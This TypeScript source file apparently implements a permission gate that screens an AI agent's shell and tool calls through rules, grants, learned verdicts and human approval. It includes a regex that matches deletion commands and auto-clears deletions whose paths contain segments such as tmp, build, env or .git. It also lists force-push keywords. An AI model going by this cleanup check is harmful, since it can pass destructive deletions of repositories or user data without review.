/**
 * PermGateRuntime: the host-facing gate. Holds a compiled ruleset, a
 * session-scoped grant registry, an audit mirror, the verdict-learning store,
 * and the event feed. `apply` (index.ts) wires it onto the `tools/pre-execute`
 * waterfall and settles learning on `tools/result`.
 *
 * It is constructed either by the cordis `apply` (from config) or directly in
 * tests with a plain ruleset, so the whole decision path is exercised without a
 * live harness.
 */
import { readFileSync } from 'node:fs'
import { homedir } from 'node:os'
import { createHash } from 'node:crypto'
import { makeEntry, MemoryAuditMirror, type AuditEntry, type AuditOutcome, type DecisionSource } from './audit.js'
import { resolvePermissiveStrategies, type PermGateConfig, type PermissiveStrategies, type RulesConfig } from './config.js'
import type { ClassifierConfig } from './classifier.js'
import { appendAllowCommand, listAllowCommands, listAllowFromRulesDoc, replaceAllowCommands } from './allowlist.js'
import { decide, type FinalDecision, type GrantResolver } from './engine.js'
import { keywordScanText, type ScanKeyPolicy } from './scan-text.js'
import { EventLog, type GateEvent, saveEventSnapshots } from './events.js'
import { decideRules, type ToolCallContext } from './evaluate.js'
import { canonicalizeCall, GrantRegistry } from './grant.js'
import { learnKey, operationFingerprint, RiskLearning } from './learning.js'
import { ArtifactRegistry } from './path.js'
import { classifyRisk, classifyRiskWith, graderNote, RISK_SYSTEM_PROMPT_VERSION, type RiskRequest, type RiskVerdict } from './risk.js'
import { askDoubtKinds, buildAskContext, humanBrief, humanCardLine, humanCommand, toEventFields, toGraderPayload, type AskContext } from './ask-context.js'
import { readScriptContents, scriptRefs, scriptsFullyCovered } from './script-review.js'
import { pathsRealInsideWorkspace } from './workspace-bound.js'
import { DEFAULT_MAX_ARG_CHARS, redactCommandText } from './redact.js'
import { executableVariants, normalizeCommandText } from './command-normalize.js'
import { completeViaHost, DEFAULT_HOST_MODEL, type HostLlmLike, type HostModelSelection } from './host-llm.js'
import { chatCompletion } from './classifier.js'
import {
  coerceRuleAction,
  compileDocument,
  compileRulesObject,
  documentHash,
  extractPathCandidates,
  parsePermissionsDocument,
  type CompiledRuleEntry,
  type CompiledRuleset,
  type RuleAction,
} from './rule.js'
import { decomposeShellCommand } from './shell.js'
import type { NetworkTarget } from './network.js'
import { extractAgentCandidates } from './agent-identity.js'
import { resolveRuleChain } from './rule-chain.js'
import { DEFAULT_DENY_KEYWORDS, DEFAULT_DENY_KEYWORD_EXEMPT_TOOLS } from './deny-defaults.js'
import { permissionPresetOf, presetInScope, type SessionEventLike } from './preset.js'
import { resolveTierMode, type UnattendedMode } from './unattended.js'
import { resolveGatePresets } from './config.js'

/**
 * The flat blacklist entries that encode the same intent as the P0 protected-branch push
 * floor. `allowProtectedBranchPush` exempts exactly these (and the floor itself) — every
 * other keyword and floor branch stays armed.
 */
const PUSH_FLOOR_KEYWORDS: ReadonlySet<string> = new Set(['push --force', 'force-push', 'force push'])

/**
 * The gate's answer to the host's pre-execute waterfall.
 *
 * `displayReason` is part of the host's own ask contract: the registry forwards it
 * to `approval/request` for presentation only, while `reason` remains the durable,
 * machine-readable text that rules, audit and grants key off. Keeping the human-
 * facing explanation in a separate field is what lets the popup say *what is about
 * to happen* without polluting the record used for decisions.
 */
export interface PreToolDecisionLike {
  kind: 'deny' | 'ask'
  reason: string
  displayReason?: { readonly en: string; readonly [locale: string]: string }
}

/** The sandbox hook's verdict for one allowed shell call (appcontainer seam). */
export type SandboxRewriteOutcome =
  | { readonly kind: 'wrap'; readonly command: string }
  | { readonly kind: 'deny'; readonly reason: string }

/**
 * The P2 rule chain's own verdict for one call, as reported by
 * {@link PermGateRuntime.explainRules}. Distinct from the gate's effective
 * verdict: a P0 hard-deny or a preset deny-keyword fires *before* this layer and
 * never leaves a rule index behind, so a differing pair is information rather
 * than a contradiction.
 */
export interface RuleExplanation {
  readonly action: RuleAction
  readonly reason: string
  readonly ruleIndex: number | undefined
  readonly rule: CompiledRuleEntry | undefined
  readonly defaultAction: RuleAction
}

/** Locate a rule by its chain-wide index (deny entries first, then allow, then ask). */
function findRuleByIndex(ruleset: CompiledRuleset, index: number): CompiledRuleEntry | undefined {
  return (
    ruleset.deny.find((entry) => entry.index === index) ??
    ruleset.allow.find((entry) => entry.index === index) ??
    ruleset.ask.find((entry) => entry.index === index)
  )
}

/** Which layer of the chain produced a decision, from its stage. */
function sourceOfStage(stage: FinalDecision['stage'], reason: string): DecisionSource {
  switch (stage) {
    case 'hard-deny':
      return 'hard-deny'
    case 'grant':
      return 'grant'
    case 'rule':
      return 'rule'
    case 'classifier':
      return 'classifier'
    default:
      return reason.startsWith('permissive') ? 'permissive' : 'default'
  }
}

/**
 * The pure policy outcome for one call, as reported by
 * {@link PermGateRuntime.explainCall}. Same chain as the host-facing decision,
 * minus every side effect and minus the session-state layers.
 */
export interface CallExplanation {
  readonly action: RuleAction
  readonly reason: string
  readonly source: DecisionSource | 'deny-keyword' | 'cleanup-safe'
  readonly ruleIndex?: number
}

export interface ToolExecutionLike {
  readonly name: string
  readonly arguments: Record<string, unknown>
  readonly commandText?: string
  readonly cwd?: string
  readonly sessionId?: string
  readonly parentAuthorized?: boolean
  readonly signal?: AbortSignal
  /** Host-minted execution id; the correlation key for an ask's terminal answer. */
  readonly callId?: string
  /**
   * The host agent face. DSH carries the session here — `exec.sessionId` and
   * `exec.cwd` are usually absent — so the session id and workspace cwd must be
   * read from `agent.session.id` / `agent.session.header.cwd`.
   */
  readonly agent?: {
    /** The agent's own session id (DSH ≥ 0.1.2 exposes it beside `session`). */
    readonly sessionId?: string
    readonly session?: {
      readonly id?: string
      readonly header?: { readonly cwd?: string }
      /**
       * The durable event log, behind whichever accessor this DSH line ships:
       * a plain `events` array (0.1.1), or the `snapshotEvents()` / `ownEvents()`
       * readers 0.1.2 replaced it with. See {@link sessionEventsOf}.
       */
      readonly events?: readonly SessionEventLike[]
      readonly snapshotEvents?: () => readonly SessionEventLike[]
      readonly ownEvents?: () => readonly SessionEventLike[]
    }
  }
}

/**
 * One execution's session event log, or `undefined` when the host exposes none.
 *
 * The accessor moved between DSH lines: 0.1.1 exposed `session.events` as a
 * plain array, while 0.1.2 made the log private behind `snapshotEvents()` /
 * `ownEvents()`. Reading only `.events` therefore made {@link
 * PermGateRuntime.presetOf} return `undefined` on 0.1.2, which silently stood
 * the whole gate down (no rule, grant, deny-keyword, or P0 hard-deny decision,
 * and no audit event). Every carrier is probed, array-first; a throwing or
 * missing accessor just moves to the next one, so an unknown future shape
 * degrades to "no events" instead of breaking the decision path.
 *
 * @param exec - the execution whose owning session is inspected.
 * @returns the session's events in log order, or `undefined`.
 */
function sessionEventsOf(exec: ToolExecutionLike): readonly SessionEventLike[] | undefined {
  const session = exec.agent?.session
  for (const carrier of [session, exec]) {
    if (carrier === undefined) continue
    const direct = (carrier as { readonly events?: unknown }).events
    if (Array.isArray(direct)) return direct as readonly SessionEventLike[]
    for (const read of ['snapshotEvents', 'ownEvents'] as const) {
      const accessor = (carrier as Record<string, unknown>)[read]
      if (typeof accessor !== 'function') continue
      try {
        const events = (accessor as () => unknown).call(carrier)
        if (Array.isArray(events)) return events as readonly SessionEventLike[]
      } catch {
        // An accessor that throws is no accessor: try the next carrier.
      }
    }
  }
  return undefined
}

/** The session id of one execution (direct field, else the agent's session). */
function sessionIdOf(exec: ToolExecutionLike): string {
  if (typeof exec.sessionId === 'string' && exec.sessionId !== '') return exec.sessionId
  const id = exec.agent?.sessionId ?? exec.agent?.session?.id
  return typeof id === 'string' ? id : ''
}

/** The workspace cwd of one execution (direct field, else the session header). */
function cwdOf(exec: ToolExecutionLike): string | undefined {
  if (typeof exec.cwd === 'string' && exec.cwd !== '') return exec.cwd
  const cwd = exec.agent?.session?.header?.cwd
  return typeof cwd === 'string' && cwd !== '' ? cwd : undefined
}

/**
 * The face of a `tools/result` payload this plugin inspects: a human rejection
 * surfaces as `isError` plus the approval seam's reason message (see findings E3).
 */
export interface ToolResultLike {
  readonly isError?: boolean
  readonly error?: { readonly message?: string }
}

/**
 * One ask awaiting the human's answer. The event context is snapshotted when
 * the ask is recorded, because the `approval/request` observer has no execution
 * object of its own — the terminal event must still carry the right session and
 * file chips.
 */
interface PendingAsk {
  readonly reason: string
  readonly tool: string
  readonly sessionId: string
  readonly files: readonly string[]
  readonly baseDir?: string
  /** Snapshot file key: used to load pre-change snapshots for review. */
  readonly snapshotId: number
  /** Set when this ask also registered a learning candidate (drives the progress chip). */
  readonly learningKey?: string
  /**
   * The card the human was shown, kept so the terminal event can carry it.
   * Without this the approval list shows only the audit `reason` and a past
   * decision cannot be read back — the popup's explanation existed for seconds
   * and then vanished.
   */
  readonly humanBrief?: string
  readonly humanCommand?: string
  readonly doubtKinds?: readonly string[]
}

export interface PermGateRuntimeOptions extends PermGateConfig {
  /**
   * Live read of the root `defaultAction`. The host hands `.volatile()` fields to
   * `apply` as refs, so the value spread into these options may be a ref object —
   * read through this hook at (re)compile time instead, and let
   * `coerceRuleAction` refuse anything that is not a literal action (issue #6).
   */
  readonly readDefaultAction?: () => unknown
  /** Workspace root for chain resolution. Defaults to process.cwd(). */
  readonly cwd?: string
  readonly onRulesChanged?: (ruleset: CompiledRuleset) => void
  readonly now?: () => number
  /**
   * Test/direct-use injection replacing the HTTP risk grader. Return
   * `unresolved` (or omit this hook) to stay on the human seam — fail-closed.
   */
  readonly riskHook?: (req: RiskRequest) => Promise<RiskVerdict>
  /** Optional live source of the Permissive tier (e.g. a DSH settings namespace). */
  readonly readPermissive?: () => PermissiveState
  /** Optional live source of the YOLO tier switch (never human-confirm; block-on-danger). */
  readonly readYolo?: () => boolean
  /**
   * Optional live source of the YOLO workspace exemption: stop treating "the target could
   * not be pinned down" as a danger signal. Only `permissive-yolo` reads it, and only a
   * *location*-kind opacity qualifies — invisible content, deletes and remote writes never do.
   */
  readonly readYoloWorkspaceExempt?: () => boolean
  /**
   * Optional live source of the degraded-review switch: with no reviewer able to grade
   * an ask, decide on the deterministic nets instead of parking it on a human.
   */
  readonly readRulesFallback?: () => boolean
  /**
   * Optional live sources of the two `safenet` switches. Each says whether that
   * implementation exists at all, and each owns exactly one preset (`permissive-mech` for
   * pass, `permissive-snet` for ask), so flipping one cannot change another tier.
   */
  readonly readSafenetPass?: () => boolean
  readonly readSafenetAsk?: () => boolean
  /**
   * Live read of the `allowProtectedBranchPush` opt-out (volatile setting, default false
   * keeps the P0 protected-branch floor). When true the floor steps aside AND the three
   * flat push keywords in the deny-keyword blacklist are exempted — the keyword layer runs
   * before every ask, so leaving them armed would make the switch a silent no-op. Nothing
   * else widens: wipes, redirects, credentials and the rest of the floor stay armed, and
   * the seeded `git.push-force` rule still asks a person.
   */
  readonly readAllowProtectedBranchPush?: () => boolean
  /**
   * Live read of `credWriteExemptFamilies` — the readwrite rung of the credential-family
   * ladder. Consulted ONLY by the engine's credential-store write clause; already filtered
   * to the family roster by the wiring.
   */
  readonly readCredWriteExemptFamilies?: () => readonly string[]
  /**
   * Optional live source of the script-review switch: attach the body of every script a
   * call runs to the review, so the grader and the human judge code, not a filename.
   * Defaults to on (`config.scriptReview`).
   */
  readonly readScriptReview?: () => boolean
  /** Optional live source of the per-argument char ceiling the grader payload is redacted with (issue #12). */
  readonly readGraderArgMaxChars?: () => number
  /** Optional live source of the llmAssist receiver setup (endpoint/model/secret/timeout). */
  readonly readClassifyConfig?: () => ClassifierConfig
  /**
   * Optional live source of the host-review reasoning effort. Undefined/empty
   * omits the field entirely — see {@link hostEffort} (issue #8).
   */
  readonly readClassifyEffort?: () => string | undefined
  /**
   * Optional live receiver source: `'custom'` (an OpenAI-compatible endpoint,
   * default) or `'host'` (the DSH host `llm` service — the model-group setup
   * the user already configured, via {@link hostLlm}).
   */
  readonly readClassifySource?: () => 'custom' | 'host'
  /** The host `llm` service (typed minimally); `undefined` disables the host receiver. */
  readonly hostLlm?: HostLlmLike
  /**
   * Live model-group selection for the host receiver (e.g. DSH's
   * agentDefaultModel.currentSelection, possibly overridden from settings).
   */
  readonly readHostModel?: () => HostModelSelection | undefined
  /**
   * Optional live source of the verdict-learning state. When unset, the static
   * `riskLearning` / `riskThreshold` options apply.
   */
  readonly readRiskLearning?: () => RiskLearningState
  /**
   * Optional live switch for learning sedimentation (default on while verdict
   * learning is enabled): a threshold-reached key's confirmed fingerprint
   * becomes a deterministic auto-allow — no LLM round-trip, and it survives
   * the llmAssist switch because the human confirmations already happened.
   */
  readonly readRiskSediment?: () => boolean
  /**
   * Optional live source of the deny-keyword blacklist. `undefined` or an
   * empty array applies the preset `DEFAULT_DENY_KEYWORDS` (the blacklist is
   * protective and never silently off); a non-empty array replaces the preset.
   */
  readonly readDenyKeywords?: () => readonly string[] | undefined
  /**
   * Optional live source of the **appended** deny keywords. Unlike `readDenyKeywords`,
   * which replaces the preset, this extends whatever list is live — the way to protect a
   * long-tail secret without copying fifty preset entries into a profile.
   */
  readonly readDenyKeywordsExtra?: () => readonly string[] | undefined
  /**
   * Optional live source of the tool names exempted from the deny-keyword layer ONLY
   * (issue #11). `undefined` from the reader (or an absent reader) applies the preset
   * `DEFAULT_DENY_KEYWORD_EXEMPT_TOOLS`; an explicit empty array disables every
   * exemption. Listing a tool never auto-allows it — P0, the credential pre-screen and
   * the rule chain still run against it.
   */
  readonly readDenyKeywordExemptTools?: () => readonly string[] | undefined
  /**
   * Optional live source of the user-declared credential paths, consulted by P0's read
   * and mutation checks (see `config.credentialPaths`).
   */
  readonly readCredentialPaths?: () => readonly string[] | undefined
  /**
   * Optional live source of the argument keys treated as document bodies / as operations,
   * on top of the built-in lists (`extraContentArgKeys`, `extraOperationArgKeys`).
   */
  readonly readExtraContentArgKeys?: () => readonly string[] | undefined
  readonly readExtraOperationArgKeys?: () => readonly string[] | undefined
  /**
   * Optional live source of the session's effective approval policy (`'ask'` /
   * `'never'`), normally `approval.effectivePolicy(agent.session)`. Under
   * `'never'` the DSH approval seam rejects every request before any answerer
   * runs, so an ask the gate cannot answer degrades to passthrough instead of
   * becoming a denial that reads as "the user rejected tool ...".
   */
  readonly readApprovalPolicy?: (exec: ToolExecutionLike) => string | undefined
  /** Persistence path for verdict learning; `undefined` keeps it in memory. */
  readonly learningFile?: string
  /**
   * Learning scope; a live getter so the setting takes effect without a restart.
   * `global` (default) keeps the historical cross-session behaviour, `session`
   * isolates the store so one session cannot farm a rule for the others.
   */
  readonly readLearningScope?: () => 'global' | 'session'
  /** The session the runtime acts for (used by `session` scope). */
  readonly sessionId?: string | (() => string | undefined)
  /** Persistence path for the decision-event feed; `undefined` disables it. */
  readonly eventsFile?: string
  /**
   * Directory for per-event pre-change file snapshots; `undefined` disables the
   * review page's diff/revert data plane (events are still recorded).
   */
  readonly snapshotsDir?: string
  // ─── Network approval seam ──────────────────────────────────────────
  /**
   * Raise one interactive approval request on behalf of a subprocess network
   * connection. Wired by `apply` to the DSH `approval` service
   * (`approval.request`), which routes the prompt to the agent, appends the
   * `approval/asked` + `approval/decided` audit pair, and applies the session
   * policy before any answerer runs.
   *
   * Absent (or throwing) means the connection cannot ride the seam and the
   * gate fails closed to `deny`. Only `'allowed-once'` is treated as an allow.
   */
  readonly requestApproval?: (req: NetworkApprovalRequest) => Promise<ApprovalOutcomeLike>
  /**
   * How long one approved network target stays approved for the session (ms).
   * A single shell command routinely opens many connections to the same host;
   * without this the human would be prompted once per connection.
   * Default 30 minutes.
   */
  readonly networkGrantTtlMs?: number
  // ─── Rules in the settings namespace (dual-source) ──────────────────
  /**
   * Live settings-sourced rules document (the `dsh-perm-gate-rules` namespace),
   * read on every (re)compile. When it carries a real configuration — entries or
   * a non-default `defaultAction` — it takes precedence over `rulesFile` and the
   * rule chain (settings first, file fallback); `undefined` means "namespace
   * still at bare defaults", and the file paths run unchanged.
   */
  readonly readRulesDocument?: () => RulesConfig | undefined
  /**
   * Settings-backed allowlist writer. When wired (the settings service is
   * available), {@link approveAllowEverywhere} / {@link setAllowlist} go through
   * it instead of rewriting the rules file; a falsy verdict (no scope, rejected
   * write) falls back to the file path.
   */
  readonly allowlistWriter?: {
    readonly append: (pattern: string, reason: string) => boolean
    readonly replace: (patterns: readonly string[], reason: string) => boolean
  }
}

export type CallDecision = 'allow' | 'deny' | 'ask'

/** The effective Permissive tier state read per tool call. */
export interface PermissiveState {
  readonly enabled: boolean
  readonly strategies: PermissiveStrategies
}

/** The effective verdict-learning state read per decision. */
export interface RiskLearningState {
  readonly enabled: boolean
  readonly threshold: number
}

/** Upper bound on in-flight learning candidates awaiting `tools/result`. */
const PENDING_CAP = 100

/**
 * Bound on retained call clearances. An in-call approval is raised microseconds
 * after the gate's decision, so the store only ever holds the calls currently
 * executing; the cap keeps a pathological producer from growing it.
 */
const CLEARED_CALL_CAP = 256

/**
 * How long a clearance may answer an in-call approval. Generous next to one tool
 * call's lifetime, short enough that a stale entry cannot outlive its call.
 */
const CLEARED_CALL_TTL_MS = 5 * 60_000

/**
 * The sandbox-escalation ask marker. `@deepseek-ai/dsh-sandbox`'s
 * `approveEscalation` builds `escalate sandbox to <mode>: <justification>` for the
 * approval request it raises from inside a shell/fs tool body. The request carries
 * no structural kind field, so this reason text is the only discriminator; an
 * unrecognized wording fails closed (the request is forwarded to the human).
 */
const SANDBOX_ESCALATION_REASON = /^escalate sandbox to (workspace-write|danger-full-access): /

// --- Deterministic cleanup pre-screen ----------------------------------------
// Pattern for shell deletion commands (rm, rmdir, Remove-Item) with flags.
const SHELL_DELETE_RE = /^(?:rm|rmdir|Remove-Item)\b/i
// Temp/build artifact directory name patterns (case-insensitive match on each path segment).
const REGENERABLE_SEGMENT = /(?:^|[\\/])(?:temp|tmp|test[-_]clone|node_modules|\.cache|dist|build|__pycache__|\.pytest_cache|\.git|\.next|\.nuxt|coverage|\.tox|\.venv|venv|env|\.mypy_cache|\.parcel-cache)(?:[\\/]|$)/i
// Workspace-relative path tokens that are always regenerable.
const REGENERABLE_TOKENS = /^(?:node_modules|\.next|__pycache__|\.cache|dist|build|\.git|coverage|\.pytest_cache|\.tox|\.venv|venv|env)$/i

/**
 * Deterministic pre-screen for deletion commands. Returns a reason string when
 * the deletion is clearly safe (targeting a regenerable/temp artifact inside the
 * workspace), or undefined when the LLM should decide.
 *
 * This runs BEFORE the LLM risk grader to avoid the LLM's unconditional
 * "Remove-Item → risky:deletion" bias. The LLM is still the fallback for
 * ambiguous cases.
 */
function isCleanupSafe(exec: ToolExecutionLike): string | undefined {
  const tool = exec.name
  const args = exec.arguments ?? {}

  // Only applies to shell/pwsh tools.
  if (!/^(?:pwsh|bash|sh|cmd|shell|terminal)$/i.test(tool)) return undefined

  const commandText = typeof args.command === 'string' ? args.command : undefined
  if (commandText === undefined) return undefined

  let commands: ReturnType<typeof decomposeShellCommand>['commands'] = []
  try {
    commands = decomposeShellCommand(commandText).commands
  } catch {
    return undefined
  }

  const cwd = typeof args.cwd === 'string' ? args.cwd : cwdOf(exec) ?? ''
  const posixCwd = cwd.replace(/\\/g, '/').toLowerCase()

  for (const cmd of commands) {
    if (!SHELL_DELETE_RE.test(cmd.command)) continue

    // Collect all non-flag argument tokens as potential targets.
    const targets = cmd.args.filter((a) => !a.startsWith('-'))
    if (targets.length === 0) continue

    let allSafe = true
    for (const target of targets) {
      const posixTarget = target.replace(/\\/g, '/').toLowerCase()

      // Resolve relative to cwd.
      const fullPath = posixTarget.startsWith('/') || /^[a-z]:\//i.test(posixTarget)
        ? posixTarget
        : posixCwd !== '' ? `${posixCwd}/${posixTarget}` : posixTarget

      // Check if the target path contains a regenerable segment.
      if (REGENERABLE_SEGMENT.test(fullPath)) continue

      // Check bare token (e.g. "node_modules" without path separators).
      if (REGENERABLE_TOKENS.test(target)) continue

      // Not clearly regenerable — let the LLM decide.
      allSafe = false
      break
    }

    if (allSafe) {
      return `deletion targets regenerable/temp artifacts: ${targets.join(', ')}`
    }
  }

  return undefined
}

/** The minimal approval-request face the answering gate inspects. */
export interface ApprovalRequestLike {
  readonly toolName?: string
  readonly callId?: string
  readonly reason?: string
}

/** A closed approval outcome, structurally the DSH seam's `ApprovalOutcome`. */
export type ApprovalOutcomeLike = 'allowed-once' | 'rejected' | 'cancelled' | 'unavailable'

/**
 * One approval ask the gate raises on behalf of a subprocess network
 * connection. Structurally the subset of the DSH `ApprovalRequest` the gate
 * supplies — the host service adds the borrowed session/log handling.
 *
 * `displayReason` is the host's own field (`ApprovalRequestEvent`), for localized
 * presentation that is deliberately never persisted into the audit pair. It exists
 * so a human can be shown *what is about to happen* rather than one opaque
 * internal sentence; `reason` stays the durable, machine-readable record.
 */
export interface NetworkApprovalRequest {
  /** The host agent the question is asked on behalf of (routes the prompt). */
  readonly agent: unknown
  /** The tool whose subprocess opened the connection. */
  readonly toolName: string
  /** The exact tool call, when the host gave one — lets the UI attach the prompt. */
  readonly callId?: string
  readonly reason: string
  /** Presentation-only text, keyed by locale (`en` required). */
  readonly displayReason?: { readonly en: string; readonly [locale: string]: string }
  readonly signal?: AbortSignal
}

/** The attribution the proxy layer receives for one connection. */
export interface ShellAttribution {
  readonly tool: string
  readonly callId?: string
  /** The host agent, needed to route an approval request. */
  readonly agent?: unknown
  readonly sessionId: string
  readonly signal?: AbortSignal
}

/** One in-flight shell execution, retained for proxy-layer attribution. */
interface InFlightShell {
  readonly key: string
  readonly tool: string
  readonly callId?: string
  readonly agent?: unknown
  readonly sessionId: string
  readonly signal?: AbortSignal
  readonly at: number
}

/** A shell whose result never arrived is dropped after this long (ms). */
const IN_FLIGHT_SHELL_TTL_MS = 30 * 60_000

/** Tool names that execute a command string (mirrors evaluate's shell roster). */
const SHELL_TOOL_NAMES: ReadonlySet<string> = new Set(['shell', 'terminal', 'bash', 'pwsh', 'sh', 'cmd', 'powershell'])

/** Whether a tool name runs a shell command. */
function isShellToolName(name: string): boolean {
  return SHELL_TOOL_NAMES.has(name)
}

/** The session-grant key for one network target (scheme/host/port). */
function networkGrantKey(sessionId: string, target: NetworkTarget): string {
  return `${sessionId}|${target.scheme ?? ''}|${target.host}|${target.port ?? ''}`
}

/**
 * One call the gate positively allowed, retained so an approval raised from inside
 * that same call (the sandbox escalation) can be answered from the verdict that
 * already cleared it. Keyed by the host's execution id, which the approval request
 * repeats as its `callId`.
 */
interface ClearedCall {
  readonly tool: string
  readonly reason: string
  /** The decision path that cleared it, e.g. `llm-safe` / `rule` / `grant`. */
  readonly verdict: string
  /** The audit source for the auto-answer. */
  readonly source: DecisionSource
  readonly sessionId: string
  readonly files: readonly string[]
  readonly baseDir?: string
  readonly at: number
}

export class PermGateRuntime {
  private ruleset: CompiledRuleset
  private readonly grants: GrantRegistry

  /** 只读授权清单（TUI `/gate grants`）：工具名 / 到期时间 / 剩余次数。 */
  listGrants(): Array<{ tool: string; expiresAt: number; remaining: number }> {
    return this.grants.list()
  }
  private readonly artifacts = new ArtifactRegistry()
  private readonly audit = new MemoryAuditMirror()
  private readonly cache = new Map<string, CompiledRuleset>() // hash -> compiled
  private readonly permissiveEnabled: boolean
  private readonly strategies: PermissiveStrategies
  /** Presets in which this gate is active at all; outside them it stands down. */
  private readonly gatePresets: readonly string[]
  /** Extra tool names the user classified as safe (config `autoAllowTools`). */
  private readonly autoAllowExtra: ReadonlySet<string>
  // ─── Network seam (T2.11) ───────────────────────────────────────────
  /** In-flight shell executions, for proxy-layer network attribution. */
  private readonly inFlightShells = new Map<string, InFlightShell>()
  /** Stable key per execution object (the host call id is not always present). */
  private readonly shellKeys = new WeakMap<object, string>()
  private shellSeq = 0
  /** Session-scoped network grants: grantKey -> expiry epoch ms. */
  private readonly networkGrants = new Map<string, number>()
  private readonly networkGrantTtlMs: number
  /**
   * Cache of the permission-preset fold. The key is the log's length plus the
   * identity of its LAST event: a session's log only appends, so "same length
   * and same last event" means the last `permission/preset` event is unchanged.
   * Identity of the tail — not of the array — is the key because DSH 0.1.2's
   * `snapshotEvents()` answers every read with a fresh array over the same
   * frozen events, which would otherwise re-fold on every tool call.
   */
  private presetCache: { length: number; last: SessionEventLike | undefined; preset: string | undefined } | undefined
  /**
   * Last stand-down announced per session (sessionId → the out-of-scope preset
   * name, `''` when the session records none). Bounded by the session count and
   * only read on the stand-down path — the in-scope path never touches it.
   */
  private readonly standDownAnnounced = new Map<string, string>()
  private readonly learning: RiskLearning
  private readonly events?: EventLog
  /** Learning candidates awaiting human approval + execution (call fingerprint → candidate). */
  private readonly pending = new Map<string, { key: string; fp: string; ctx: string }>()
  /**
   * Asks awaiting the human's terminal answer, keyed by {@link askKey}. Both the
   * approval observer (primary) and `tools/result` (fallback) settle an entry by
   * deleting it — "delete on settle" is the whole de-duplication rule, so a
   * missing `callId` or an untriggered observer can never lose a record.
   */
  private readonly pendingAsks = new Map<string, PendingAsk>()
  /**
   * Calls the gate positively allowed, keyed by the host execution id. An approval
   * raised from *inside* such a call (the sandbox escalation) is answered here
   * instead of prompting the human — see {@link answerEscalation}.
   */
  private readonly cleared = new Map<string, ClearedCall>()

  constructor(private readonly options: PermGateRuntimeOptions = {}) {
    this.grants = new GrantRegistry('__session__', options.now)
    this.permissiveEnabled = options.permissive ?? false
    // An embedding that never states a scope keeps the historical behaviour
    // (the gate acts in every preset); the plugin always passes the resolved
    // scope from `resolveConfig`, whose product default is `['permissive']`.
    this.gatePresets = options.gatePresets === undefined ? ['*'] : resolveGatePresets(options.gatePresets)
    this.autoAllowExtra = new Set(
      (options.autoAllowTools ?? []).filter((name) => typeof name === 'string' && name !== ''),
    )
    this.strategies = resolvePermissiveStrategies(options.permissiveStrategies)
    this.networkGrantTtlMs = options.networkGrantTtlMs ?? 30 * 60_000
    this.learning = new RiskLearning(options.learningFile, {
      threshold: () => this.liveRiskLearning().threshold,
      scope: () => this.options.readLearningScope?.() ?? this.options.learningScope ?? 'global',
      // The store is one instance shared by every session, so the identity
      // must be supplied per DECISION, not per instance: each learning call is
      // wrapped in withLearningSession(exec). A static getter here would put
      // every session's confirmations into the namespace of whatever session
      // happened to call first.
      sessionId: () => this.learningSession,
      now: options.now,
    })
    this.events = options.eventsFile !== undefined
      ? new EventLog(options.eventsFile, options.now, options.snapshotsDir)
      : undefined
    this.ruleset = this.compileInline(options)
  }

  /** The session the in-flight learning operation acts for (see withLearningSession). */
  private learningSession: string | undefined

  /**
   * Run one learning operation as the session that owns `exec`. `session`
   * scope keys every confirmation by this identity, so it must be set at the
   * call, not at construction; the finally-clause keeps a stale identity from
   * leaking into an unrelated session's decision.
   */
  private withLearningSession<T>(exec: ToolExecutionLike | undefined, fn: () => T): T {
    const previous = this.learningSession
    this.learningSession = exec === undefined ? previous : sessionIdOf(exec) || undefined
    try {
      return fn()
    } finally {
      this.learningSession = previous
    }
  }

  private compileInline(options: PermGateRuntimeOptions): CompiledRuleset {
    const empty: CompiledRuleset = {
      defaultAction: this.effectiveDefaultAction(options),
      deny: [], allow: [], ask: [],
      caseInsensitivePaths: options.caseInsensitivePaths ?? true,
    }

    // Every other path yields a ruleset whose default came from a document; a
    // document is validated, but the action is still coerced so one bad source
    // can never hand the runtime an action it has no branch for.
    const settle = (rs: CompiledRuleset): CompiledRuleset => {
      const action = coerceRuleAction(rs.defaultAction)
      return action === rs.defaultAction ? rs : { ...rs, defaultAction: action }
    }

    // Settings-first (dual-source): a configured `dsh-perm-gate-rules`
    // namespace overrides every file path — the gate then loads with zero
    // filesystem dependency. Bare defaults (nothing configured) fall through
    // to the file sources below. Compile errors propagate: the constructor
    // fails loud, and `reload()` keeps the previous rules on a hot change.
    const settingsDoc = options.readRulesDocument?.()
    if (settingsDoc !== undefined) {
      const hash = documentHash(JSON.stringify(settingsDoc))
      const hit = this.cache.get(hash)
      if (hit !== undefined) return settle(hit)
      const compiled = compileRulesObject(settingsDoc, {
        maxGlobStars: 2,
        caseInsensitivePaths: options.caseInsensitivePaths ?? true,
      })
      this.cache.set(hash, compiled)
      return settle(compiled)
    }

    // Chain mode: when searchUp is enabled, use the multi-file chain resolver.
    if (options.searchUp === true) {
      const cwd = options.cwd ?? process.cwd()
      const rulesFile = options.rulesFile !== undefined ? options.rulesFile : 'rules.yml'
      try {
        return settle(resolveRuleChain(cwd, {
          rulesFile,
          searchUp: true,
          fallbackPath: options.fallbackPath,
          badFilePolicy: options.badFilePolicy ?? 'fail',
          maxChainLength: options.maxChainLength ?? 10,
        }, {
          maxGlobStars: 2,
          caseInsensitivePaths: options.caseInsensitivePaths ?? true,
        }))
      } catch {
        return empty
      }
    }

    // Single-file mode (legacy): read and compile one rules file.
    const text = options.rulesFile !== undefined ? readFileSafe(options.rulesFile) : ''
    if (text === '') return empty
    const hash = documentHash(text)
    const hit = this.cache.get(hash)
    if (hit !== undefined) return settle(hit)
    const doc = parsePermissionsDocument(text)
    const compiled = compileDocument(doc, {
      maxGlobStars: 2,
      caseInsensitivePaths: options.caseInsensitivePaths ?? true,
    })
    this.cache.set(hash, compiled)
    return settle(compiled)
  }

  /**
   * The root default action, read live (the config field is volatile) and
   * validated. An unrecognised value — most often a `.volatile()` ref that
   * reached the options un-unwrapped — fails **closed** to `ask`: previously it
   * became the ruleset default verbatim, both the deny and ask branches missed
   * it, and every unmatched call was allowed without review (issue #6).
   */
  private effectiveDefaultAction(options: PermGateRuntimeOptions): RuleAction {
    const raw = options.readDefaultAction !== undefined
      ? options.readDefaultAction()
      : options.defaultAction
    return coerceRuleAction(raw)
  }

  /** Reload rules from disk (HMR); on failure keeps the previous rules. */
  reload(): boolean {
    try {
      const next = this.compileInline(this.options)
      this.ruleset = next
      this.options.onRulesChanged?.(next)
      return true
    } catch {
      return false // keep previous rules; never crash the host
    }
  }

  get auditEntries(): readonly AuditEntry[] {
    return this.audit.entries
  }

  grantCount(): number {
    return this.grants.size
  }

  get defaultAction(): string {
    return this.ruleset.defaultAction
  }

  ruleCount(): number {
    return this.ruleset.deny.length + this.ruleset.allow.length + this.ruleset.ask.length
  }

